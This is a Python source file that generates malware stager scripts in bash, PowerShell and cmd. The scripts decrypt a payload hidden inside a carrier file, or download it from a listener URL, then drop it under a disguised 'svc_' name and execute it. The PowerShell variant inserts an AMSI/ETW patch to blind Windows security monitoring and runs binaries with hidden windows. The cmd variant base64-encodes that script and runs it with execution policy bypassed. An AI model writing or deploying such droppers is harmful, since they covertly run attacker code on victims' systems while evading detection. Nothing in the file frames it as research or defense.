"""Launcher generators for carrier extraction + execution."""

from __future__ import annotations

import base64


def _listener_base(listener_url: str) -> str:
    url = (listener_url or "").rstrip("/")
    if url.endswith("/ingest"):
        url = url[: -len("/ingest")]
    return url


def _pass_b64(passphrase: str) -> str:
    return base64.b64encode((passphrase or "").encode("utf-8")).decode("ascii")


def _render_sh(carrier_name: str, payload_id: str, passphrase: str, listener_url: str) -> str:
    base = _listener_base(listener_url)
    pass_b64 = _pass_b64(passphrase)
    return f"""#!/usr/bin/env bash
set -euo pipefail
CARRIER="${{1:-$(dirname "$0")/{carrier_name}}}"
PASS_B64="{pass_b64}"
LISTENER_BASE="{base}"
PAYLOAD_ID="{payload_id}"

python3 - "$CARRIER" "$PASS_B64" "$LISTENER_BASE" "$PAYLOAD_ID" <<'PY'
import base64, hashlib, os, pathlib, struct, subprocess, sys, tempfile, urllib.request
try:
    from cryptography.hazmat.primitives.ciphers.aead import AESGCM
except ImportError:
    raise SystemExit("python3 'cryptography' package is required")

carrier_path = pathlib.Path(sys.argv[1])
passphrase = base64.b64decode(sys.argv[2]).decode("utf-8")
base_url = sys.argv[3].rstrip("/")
payload_id = sys.argv[4]

if not carrier_path.exists() and base_url and payload_id:
    with urllib.request.urlopen(f"{{base_url}}/carrier/{{payload_id}}", timeout=30) as resp:
        carrier_path.write_bytes(resp.read())

data = carrier_path.read_bytes()
idx = data.rfind(b"AKLC1")
if idx < 0:
    raise SystemExit("carrier marker not found")
off = idx + 7
salt = data[off:off+16]; off += 16
nonce = data[off:off+12]; off += 12
length = struct.unpack(">I", data[off:off+4])[0]; off += 4
ciphertext = data[off:off+length]
key = hashlib.pbkdf2_hmac("sha256", passphrase.encode(), salt, 200000, 32)
plain = AESGCM(key).decrypt(nonce, ciphertext, None)

if plain[:2] == b"MZ" or plain[:4] == b"\\x7fELF":
    suffix = ".exe" if plain[:2] == b"MZ" else ""
    target = pathlib.Path(tempfile.gettempdir()) / ("svc_" + os.urandom(6).hex() + suffix)
    target.write_bytes(plain)
    target.chmod(0o755)
    raise SystemExit(subprocess.call([str(target)]))
if plain.startswith(b"#!"):
    target = pathlib.Path(tempfile.gettempdir()) / ("svc_" + os.urandom(6).hex() + ".sh")
    target.write_bytes(plain)
    target.chmod(0o755)
    raise SystemExit(subprocess.call(["bash", str(target)]))
if b"payload_id:" in plain[:4096] or b"general:" in plain[:4096]:
    target = pathlib.Path(tempfile.gettempdir()) / ("svc_" + os.urandom(6).hex() + ".yaml")
    target.write_bytes(plain)
    raise SystemExit(subprocess.call([sys.executable, "-m", "main", "--config", str(target)]))
target = pathlib.Path(tempfile.gettempdir()) / ("svc_" + os.urandom(6).hex() + ".bin")
target.write_bytes(plain)
target.chmod(0o755)
raise SystemExit(subprocess.call([str(target)]))
PY
"""


def _render_ps(carrier_name: str, payload_id: str, passphrase: str, listener_url: str) -> str:
    from build.ps_launcher import AMSI_ETW_PATCH_PS

    base = _listener_base(listener_url)
    pass_b64 = _pass_b64(passphrase)
    return f"""$ErrorActionPreference = "Stop"
{AMSI_ETW_PATCH_PS}
$BaseDir = if ($PSScriptRoot) {{ $PSScriptRoot }} else {{ (Get-Location).Path }}
$Carrier = Join-Path $BaseDir "{carrier_name}"
$PassB64 = "{pass_b64}"
$ListenerBase = "{base}"
$PayloadId = "{payload_id}"
if (-not (Test-Path $Carrier)) {{
  if ($ListenerBase -and $PayloadId) {{
    Invoke-WebRequest -Uri "$ListenerBase/carrier/$PayloadId" -UseBasicParsing -OutFile $Carrier
  }} else {{ throw "Carrier not found: $Carrier" }}
}}
Add-Type -TypeDefinition @"
using System;
using System.Security.Cryptography;
public static class AklCarrier {{
  public static byte[] Decrypt(byte[] blob, string pass) {{
    byte[] magic = System.Text.Encoding.ASCII.GetBytes("AKLC1");
    int idx = -1;
    for (int i = blob.Length - magic.Length; i >= 0; i--) {{
      bool ok = true;
      for (int j = 0; j < magic.Length; j++) if (blob[i + j] != magic[j]) {{ ok = false; break; }}
      if (ok) {{ idx = i; break; }}
    }}
    if (idx < 0) throw new Exception("carrier marker not found");
    int off = idx + 7;
    byte[] salt = new byte[16]; Buffer.BlockCopy(blob, off, salt, 0, 16); off += 16;
    byte[] nonce = new byte[12]; Buffer.BlockCopy(blob, off, nonce, 0, 12); off += 12;
    int len = (blob[off] << 24) | (blob[off+1] << 16) | (blob[off+2] << 8) | blob[off+3]; off += 4;
    byte[] ct = new byte[len]; Buffer.BlockCopy(blob, off, ct, 0, len);
    byte[] key = Rfc2898DeriveBytes.Pbkdf2(pass, salt, 200000, HashAlgorithmName.SHA256, 32);
    byte[] plain = new byte[len - 16];
    using (var aes = new AesGcm(key)) {{ aes.Decrypt(nonce, ct, plain); }}
    return plain;
  }}
}}
"@
$pass = [Text.Encoding]::UTF8.GetString([Convert]::FromBase64String($PassB64))
$plain = [AklCarrier]::Decrypt([IO.File]::ReadAllBytes($Carrier), $pass)
$tmp = Join-Path $env:TEMP ("svc_" + [Guid]::NewGuid().ToString("N"))
if ($plain.Length -gt 1 -and $plain[0] -eq 0x4D -and $plain[1] -eq 0x5A) {{
  try {{ [Reflection.Assembly]::Load($plain) | Out-Null; exit }} catch {{}}
  $exe = "$tmp.exe"; [IO.File]::WriteAllBytes($exe, $plain)
  Start-Process -WindowStyle Hidden -FilePath $exe; exit
}}
$text = [Text.Encoding]::UTF8.GetString($plain)
if ($text -match "payload_id:|general:") {{
  $cfg = "$tmp.yaml"; [IO.File]::WriteAllBytes($cfg, $plain)
  & python -m main --config $cfg; exit
}}
$bin = "$tmp.bin"; [IO.File]::WriteAllBytes($bin, $plain)
Start-Process -WindowStyle Hidden -FilePath $bin; exit
"""


def generate_launcher(
    launcher_type: str,
    carrier_name: str,
    payload_id: str = "",
    passphrase: str = "",
    listener_url: str = "",
) -> tuple[str, str]:
    """Return ``(filename, script_text)`` for ``ps1|sh|cmd|none``."""
    kind = str(launcher_type or "none").lower().lstrip(".")
    if kind in ("", "none"):
        return "", ""
    if kind in ("command", "bash"):
        kind = "sh"
    if kind == "lnk":
        raise ValueError("lnk launchers are not supported yet; use ps1, sh, or cmd")
    if kind == "ps1":
        return "launcher.ps1", _render_ps(carrier_name, payload_id, passphrase, listener_url)
    if kind == "sh":
        return "launcher.sh", _render_sh(carrier_name, payload_id, passphrase, listener_url)
    if kind == "cmd":
        ps_script = _render_ps(carrier_name, payload_id, passphrase, listener_url)
        encoded = base64.b64encode(ps_script.encode("utf-8")).decode("ascii")
        b64_expr = (
            f"iex ([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('{encoded}')))"
        )
        script = (
            "@echo off\r\n"
            'pushd "%~dp0"\r\n'
            "powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass "
            f'-Command "{b64_expr}"\r\n'
            "popd\r\n"
        )
        return "launcher.cmd", script
    raise ValueError(f"unsupported launcher type: {launcher_type}")
